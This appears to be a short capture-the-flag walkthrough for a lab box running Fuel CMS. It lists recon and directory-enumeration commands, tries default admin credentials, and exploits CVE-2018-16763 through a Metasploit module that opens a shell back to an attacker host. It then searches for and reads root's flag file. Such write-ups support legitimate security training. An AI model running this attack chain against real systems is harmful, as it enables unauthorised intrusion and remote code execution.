# Ignite — Walkthrough

**Difficulty:** Easy | **Category:** CMS Exploitation (Fuel CMS)

## Recon
```bash
nmap -sC -sV -p- <TARGET_IP>
whatweb http://<TARGET_IP>
```
Confirms Apache + PHP, Fuel CMS.

## Enumeration
```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
Reveals `/fuel/` admin login. Test default credentials (`admin`/`admin`) first.

## Exploitation — CVE-2018-16763
```bash
searchsploit fuel cms
```
Via Metasploit:
```
msfconsole
use exploit/multi/http/fuelcms_rce
set RHOSTS <TARGET_IP>
set LHOST <ATTACKER_IP>
run
```
Yields a shell as the web service user.

## Flag Retrieval
```bash
find / -iname "flag*" 2>/dev/null
cat /root/flag.txt
```
